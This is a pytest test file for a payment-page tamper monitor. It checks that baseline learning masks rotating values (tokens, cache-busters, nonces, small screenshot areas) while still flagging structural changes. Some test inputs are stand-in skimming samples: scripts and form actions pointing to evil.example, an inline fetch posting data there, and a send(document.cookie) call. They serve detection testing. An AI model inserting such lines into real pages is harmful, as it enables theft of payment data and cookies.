"""Phase 15: auto-learned baselines (unit tests, no browser).

The guardrail under test throughout: learning masks *values* that differ between baseline
captures and never *structure* (elements, scripts, form fields, iframes, destinations).
"""

from __future__ import annotations

import io
import re
from dataclasses import replace
from datetime import UTC, datetime

import numpy as np
import pytest
import yaml
from helpers import PAGE, context, script, snapshot
from PIL import Image

from blink_visual.capture.models import Box, RegionCapture, RequestRecord
from blink_visual.capture.normalize import VOLATILE, mask_query, normalize_dom
from blink_visual.commands.scan import _learn_count
from blink_visual.config import NormalizeConfig, VolatileAttribute, VolatileQuery
from blink_visual.detect.dom import DomDetector
from blink_visual.detect.visual import VisualDetector
from blink_visual.errors import ConfigError
from blink_visual.learn import (
    LEARNED_FILENAME,
    VOLATILE_SPAN,
    InlineRule,
    LearnedFile,
    LearnedTarget,
    QueryRule,
    VisualMask,
    _DomLearner,
    _template,
    canonical_snapshot,
    describe,
    learn_inline,
    learn_query_params,
    learn_target,
    learn_visual,
    load_learned,
    mask_images,
    save_learned,
    selector_for,
)
from blink_visual.project import Project
from blink_visual.store import Store

NOW = datetime(2026, 11, 29, 12, 0, tzinfo=UTC)


@pytest.fixture
def store(tmp_path):
    with Store(tmp_path / ".blink") as opened:
        yield opened


def page(body: str, head: str = "") -> str:
    return f"<html><head>{head}</head><body>{body}</body></html>"


def learner(*pages: str) -> _DomLearner:
    dom = _DomLearner()
    for other in pages[1:]:
        dom.compare(pages[0], other)
    return dom


# --- DOM values are learned ------------------------------------------------------------


def test_attribute_value_that_rotates_is_learned():
    dom = learner(
        page('<form id="f"><input name="csrf" value="aaa"></form>'),
        page('<form id="f"><input name="csrf" value="bbb"></form>'),
    )
    rules = dom.rules()
    assert rules.volatile_attributes == [
        VolatileAttribute(selector='form[id="f"] > input[name="csrf"]', attributes=["value"])
    ]
    assert dom.structural == []


def test_text_that_rotates_is_learned():
    dom = learner(
        page('<p class="promo">Free shipping</p><p>static</p>'),
        page('<p class="promo">Members save 10%</p><p>static</p>'),
    )
    assert dom.rules().volatile_text == ["html > body > p.promo"]


def test_url_attribute_query_value_is_learned_as_volatile_query():
    dom = learner(
        page('<img class="px" src="/pixel.gif?cb=1&x=a">'),
        page('<img class="px" src="/pixel.gif?cb=2&x=a">'),
    )
    assert dom.rules().volatile_query == [
        VolatileQuery(selector="html > body > img.px", attribute="src", params=["cb"])
    ]
    assert dom.rules().volatile_attributes == []


def test_learned_dom_rules_make_captures_equal():
    a = page('<div id="pay"><input name="t" value="1"><span class="ts">10:01</span></div>')
    b = page('<div id="pay"><input name="t" value="2"><span class="ts">10:02</span></div>')
    rules = learner(a, b).rules()
    assert normalize_dom(a, rules) == normalize_dom(b, rules)
    assert VOLATILE in normalize_dom(a, rules)


# --- structure is never learned ----------------------------------------------------------


@pytest.mark.parametrize(
    ("first", "other", "expected"),
    [
        ("<div>a</div>", '<div>a</div><script src="https://evil.example/x.js"></script>', "added"),
        (
            '<form id="f"><input name="a"></form>',
            '<form id="f"><input name="a"><input name="b"></form>',
            "added",
        ),
        ("<p>x</p>", '<p>x</p><iframe src="https://evil.example/f"></iframe>', "added"),
        ('<p class="x">a</p>', '<p class="x" data-k="1">a</p>', "appeared"),
        (
            '<script src="https://cdn.example/a.js?v=1"></script>',
            '<script src="https://cdn.example/a.js?v=2"></script>',
            "never learned",
        ),
        (
            '<form id="f" action="/pay"></form>',
            '<form id="f" action="https://evil.example/pay"></form>',
            "never learned",
        ),
        (
            '<img class="px" src="/a.gif?cb=1">',
            '<img class="px" src="https://evil.example/a.gif?cb=1">',
            "points elsewhere",
        ),
        (
            '<link rel="a" integrity="sha384-A" href="/s.css">',
            '<link rel="a" integrity="sha384-B" href="/s.css">',
            "never learned",
        ),
    ],
)
def test_structural_changes_are_reported_not_learned(first, other, expected):
    dom = learner(page(first), page(other))
    rules = dom.rules()
    assert rules.volatile_attributes == []
    assert rules.volatile_query == []
    assert any(expected in line for line in dom.structural), dom.structural


def test_selector_for_prefers_nearest_id_and_quotes_values():
    from blink_visual.capture.normalize import parse_html

    soup = parse_html('<div id="a&quot;b"><p class="x y"><input name="n"></p></div>')
    tag = soup.find("input")
    selector = selector_for(tag)
    assert selector == 'div[id="a\\"b"] > p.x.y > input[name="n"]'
    assert soup.select(selector) == [tag]


# --- URLs and query parameters -----------------------------------------------------------


def _with_urls(snap_id: str, script_url: str, request_url: str):
    return snapshot(
        id=snap_id,
        scripts=(script(script_url, "sha384-X"),),
        requests=(RequestRecord(PAGE, "GET", "document"), RequestRecord(request_url, "GET", "xhr")),
    )


def test_query_params_that_rotate_are_learned():
    snaps = [
        _with_urls("a", "https://cdn.example/w.js?v=1", "https://api.example/p?rid=1&k=x"),
        _with_urls("b", "https://cdn.example/w.js?v=2", "https://api.example/p?rid=2&k=x"),
        _with_urls("c", "https://cdn.example/w.js?v=3", "https://api.example/p?rid=3&k=x"),
    ]
    rules, structural = learn_query_params(snaps)
    assert rules == [
        QueryRule(url="https://api.example/p", params=["rid"]),
        QueryRule(url="https://cdn.example/w.js", params=["v"]),
    ]
    assert structural == []


def test_url_seen_in_only_some_captures_is_structural():
    a = _with_urls("a", "https://cdn.example/w.js", "https://api.example/p")
    b = replace(
        a, id="b", requests=(*a.requests, RequestRecord("https://new.example/c", "POST", "fetch"))
    )
    rules, structural = learn_query_params([a, b])
    assert rules == []
    assert structural == ["URL https://new.example/c only seen in some captures (capture 2)"]


def test_ambiguous_or_reordered_queries_are_not_learned():
    two = snapshot(
        id="a",
        requests=(
            RequestRecord("https://api.example/p?x=1", "GET", "xhr"),
            RequestRecord("https://api.example/p?x=2", "GET", "xhr"),
        ),
    )
    reordered = [
        snapshot(id="a", requests=(RequestRecord("https://api.example/p?x=1&y=1", "GET", "xhr"),)),
        snapshot(id="b", requests=(RequestRecord("https://api.example/p?y=1&x=1", "GET", "xhr"),)),
    ]
    assert learn_query_params([two, replace(two, id="b")])[0] == []
    assert learn_query_params(reordered)[0] == []


def test_mask_query_keeps_host_and_path():
    assert mask_query("https://a.example/p?cb=9&x=1", ["cb"]) == (
        "https://a.example/p?cb=[volatile]&x=1"
    )
    assert mask_query("https://a.example/p", ["cb"]) == "https://a.example/p"


def test_volatile_query_normalization_only_masks_named_values():
    rules = NormalizeConfig(
        volatile_query=[VolatileQuery(selector="img", attribute="src", params=["cb"])]
    )
    a = normalize_dom(page('<img src="/p.gif?cb=1">'), rules)
    b = normalize_dom(page('<img src="/p.gif?cb=2">'), rules)
    moved = normalize_dom(page('<img src="https://evil.example/p.gif?cb=3">'), rules)
    assert a == b
    assert moved != a


# --- inline scripts ------------------------------------------------------------------------


def test_template_for_rotating_nonce():
    texts = [
        'window.cfg = {nonce: "a1B2c3", build: "77"};',
        'window.cfg = {nonce: "zz9Y8x", build: "77"};',
        'window.cfg = {nonce: "Q1w2E3", build: "77"};',
    ]
    template = _template(texts)
    assert template is not None
    assert all(re.fullmatch(template, t) for t in texts)
    assert VOLATILE_SPAN in template
    # A different statement does not match the learned template.
    assert not re.fullmatch(template, 'fetch("https://evil.example", {body: "x"});')
    assert not re.fullmatch(template, 'window.cfg = {nonce: "a1"}; steal();')


def test_template_rejects_changes_beyond_tokens():
    assert _template(["var a = 1;", "var a = 1; send(document.cookie);"]) is None
    assert _template(["same", "same"]) is None


def _inline_snapshot(store, snap_id, *bodies):
    scripts = []
    for body in bodies:
        data = body.encode()
        scripts.append(
            replace(
                script(None, f"sha384-{snap_id}-{len(scripts)}"),
                sha256=store.put_blob(data, "text/javascript"),
            )
        )
    return snapshot(id=snap_id, scripts=tuple(scripts))


def test_learn_inline_and_canonical_identity(store):
    a = _inline_snapshot(store, "a", 'var n="abc123";', "var fixed = 1;")
    b = _inline_snapshot(store, "b", 'var n="def456";', "var fixed = 1;")
    rules, structural = learn_inline([a, b], store)
    assert structural == []
    assert len(rules) == 1
    assert rules[0].frame == PAGE
    learned = LearnedTarget(learned_at="x", captures=2, profiles=["p"], inline_scripts=rules)
    ca, cb = (canonical_snapshot(s, learned, store) for s in (a, b))
    assert ca.scripts[0].sha384 == cb.scripts[0].sha384  # one stable identity
    assert ca.scripts[1].sha384 == a.scripts[1].sha384  # untouched
    c = _inline_snapshot(store, "c", 'var n="x"; exfil();', "var fixed = 1;")
    assert canonical_snapshot(c, learned, store).scripts[0].sha384 == c.scripts[0].sha384


def test_inline_count_or_body_changes_are_structural(store):
    a = _inline_snapshot(store, "a", "var a = 1;")
    b = _inline_snapshot(store, "b", "var a = 1;", "var injected = 1;")
    c = _inline_snapshot(store, "c", "var a = 1; call(evil);")
    assert learn_inline([a, b], store)[1] == [f"inline scripts in {PAGE} differ in number"]
    rules, structural = learn_inline([a, c], store)
    assert rules == []
    assert "changed beyond tokens" in structural[0]


# --- visual ---------------------------------------------------------------------------------


def _png(store, array) -> str:
    buffer = io.BytesIO()
    Image.fromarray(array).save(buffer, format="PNG")
    return store.put_blob(buffer.getvalue(), "image/png")


def _visual_snapshot(store, snap_id, array):
    return snapshot(id=snap_id, blobs={"region_screenshot": _png(store, array)})


def test_small_visual_change_becomes_a_mask(store):
    base = np.full((100, 200, 3), 255, dtype=np.uint8)
    other = base.copy()
    other[10:20, 30:60] = 0
    masks, structural = learn_visual(
        [_visual_snapshot(store, "a", base), _visual_snapshot(store, "b", other)], store, "p"
    )
    assert structural == []
    assert len(masks) == 1
    mask = masks[0]
    assert mask.x <= 30 and mask.y <= 10
    assert mask.x + mask.width >= 60 and mask.y + mask.height >= 20
    before, after = base.copy(), other.copy()
    mask_images(before, after, masks, "p")
    assert (before == after).all()
    untouched = other.copy()
    mask_images(base.copy(), untouched, masks, "other-profile")
    assert (untouched == other).all()


def test_large_visual_change_is_not_learned(store):
    base = np.full((50, 50, 3), 255, dtype=np.uint8)
    other = np.zeros_like(base)
    masks, structural = learn_visual(
        [_visual_snapshot(store, "a", base), _visual_snapshot(store, "b", other)], store, "p"
    )
    assert masks == []
    assert "too much to learn as noise" in structural[0]


def test_visual_size_change_or_missing_screenshot(store):
    a = _visual_snapshot(store, "a", np.zeros((10, 10, 3), dtype=np.uint8))
    b = _visual_snapshot(store, "b", np.zeros((12, 10, 3), dtype=np.uint8))
    assert learn_visual([a, b], store, "p")[1] == [
        "payment region size differs between captures [p] (not learned)"
    ]
    assert learn_visual([a, snapshot(id="c")], store, "p") == ([], [])


def test_visual_detector_applies_learned_masks(store):
    base = np.full((100, 200, 3), 255, dtype=np.uint8)
    other = base.copy()
    other[40:60, 40:120] = 0
    region = RegionCapture("#payment", True, Box(0, 0, 200, 100))
    a = replace(_visual_snapshot(store, "a", base), payment_region=region)
    b = replace(_visual_snapshot(store, "b", other), payment_region=region)
    assert VisualDetector().detect(context(store, a, b)) != []
    learned = LearnedTarget(
        learned_at="x",
        captures=3,
        profiles=["desktop-chrome"],
        visual_masks=[VisualMask(profile="desktop-chrome", x=30, y=30, width=100, height=40)],
    )
    assert VisualDetector().detect(replace(context(store, a, b), learned=learned)) == []


def test_dom_detector_applies_learned_rules(store):
    def dom_snapshot(snap_id, token):
        html = page(f'<div id="payment"><input name="t" value="{token}"><p>Pay</p></div>')
        return snapshot(id=snap_id, blobs={"dom": store.put_blob(html.encode(), "text/html")})

    a, b = dom_snapshot("a", "111"), dom_snapshot("b", "222")
    assert DomDetector().detect(context(store, a, b)) != []
    rules = NormalizeConfig(
        strip_attributes=[],
        volatile_attributes=[VolatileAttribute(selector="input", attributes=["value"])],
    )
    learned = LearnedTarget(learned_at="x", captures=2, profiles=["p"], normalize=rules)
    assert DomDetector().detect(replace(context(store, a, b), learned=learned)) == []


# --- learn_target, the file and the project ---------------------------------------------------


def test_learn_target_end_to_end(store):
    def snap(snap_id, token, cb):
        html = page(f'<input name="csrf" value="{token}"><img class="p" src="/p.gif?cb={cb}">')
        return snapshot(
            id=snap_id,
            blobs={"dom": store.put_blob(html.encode(), "text/html")},
            requests=(RequestRecord(f"https://shop.example/p.gif?cb={cb}", "GET", "image"),),
        )

    learned = learn_target(
        {"desktop-chrome": [snap("a", "1", "1"), snap("b", "2", "2"), snap("c", "3", "3")]},
        store,
        now=NOW,
    )
    assert learned.learned_at == "2026-11-29T12:00:00Z"
    assert learned.captures == 3
    assert learned.profiles == ["desktop-chrome"]
    assert learned.query_params == [QueryRule(url="https://shop.example/p.gif", params=["cb"])]
    assert learned.normalize.volatile_attributes[0].attributes == ["value"]
    assert learned.normalize.volatile_query[0].params == ["cb"]
    assert learned.rule_count == 3
    assert describe(learned)[0] == "1 volatile attribute rule(s)"
    assert learned.structural == []


def test_learned_file_roundtrip_and_errors(tmp_path):
    path = tmp_path / LEARNED_FILENAME
    assert load_learned(path) == LearnedFile()
    target = LearnedTarget(
        learned_at="2026-11-29T12:00:00Z",
        captures=3,
        profiles=["desktop-chrome"],
        query_params=[QueryRule(url="https://a.example/x", params=["v"])],
        inline_scripts=[InlineRule(frame=PAGE, template="var a=" + VOLATILE_SPAN)],
        structural=["URL https://b.example only seen in some captures (capture 2)"],
    )
    save_learned(path, LearnedFile(targets={"checkout": target}))
    text = path.read_text("utf-8")
    assert text.startswith("# Learned by `blink baseline --learn`")
    assert load_learned(path).targets["checkout"] == target
    path.write_text("targets: {checkout: {captures: 1}}", "utf-8")
    with pytest.raises(ConfigError, match="invalid learned rules file"):
        load_learned(path)


def test_project_merges_learned_normalize_rules(tmp_path):
    (tmp_path / "blink.yaml").write_text(
        yaml.safe_dump(
            {
                "targets": [
                    {
                        "name": "checkout",
                        "url": PAGE,
                        "normalize": {"volatile_text": [".promo"]},
                    },
                    {"name": "other", "url": "https://other.example/"},
                ]
            }
        ),
        "utf-8",
    )
    assert Project.load(tmp_path / "blink.yaml").learned == {}
    rules = NormalizeConfig(strip_attributes=["nonce"], volatile_text=[".promo", ".ts"])
    save_learned(
        tmp_path / LEARNED_FILENAME,
        LearnedFile(
            targets={
                "checkout": LearnedTarget(
                    learned_at="x", captures=2, profiles=["desktop-chrome"], normalize=rules
                )
            }
        ),
    )
    project = Project.load(tmp_path / "blink.yaml")
    checkout = project.config.target("checkout")
    assert checkout.normalize.volatile_text == [".promo", ".ts"]
    assert checkout.normalize.strip_attributes == ["nonce"]
    assert project.config.target("other").normalize == NormalizeConfig()
    assert set(project.learned) == {"checkout"}


def test_normalize_merged_has_no_duplicates():
    a = NormalizeConfig(volatile_text=[".a"], remove=["#chat"])
    b = NormalizeConfig(strip_attributes=["nonce", "data-x"], volatile_text=[".a", ".b"])
    merged = a.merged(b)
    assert merged.volatile_text == [".a", ".b"]
    assert merged.strip_attributes == ["nonce", "data-x"]
    assert merged.remove == ["#chat"]


def test_canonical_snapshot_masks_learned_query_values(store):
    snap = _with_urls("a", "https://cdn.example/w.js?v=9", "https://api.example/p?rid=5&k=x")
    learned = LearnedTarget(
        learned_at="x",
        captures=2,
        profiles=["p"],
        query_params=[
            QueryRule(url="https://cdn.example/w.js", params=["v"]),
            QueryRule(url="https://api.example/p", params=["rid"]),
        ],
    )
    canonical = canonical_snapshot(snap, learned, store)
    assert canonical.scripts[0].url == "https://cdn.example/w.js?v=[volatile]"
    assert canonical.requests[1].url == "https://api.example/p?rid=[volatile]&k=x"
    assert canonical.requests[0].url == PAGE
    assert canonical_snapshot(snap, None, store) is snap


@pytest.mark.parametrize(("value", "ok"), [("2", True), ("20", True), ("1", False), ("x", False)])
def test_learn_count_bounds(value, ok):
    import argparse

    if ok:
        assert _learn_count(value) == int(value)
    else:
        with pytest.raises(argparse.ArgumentTypeError):
            _learn_count(value)
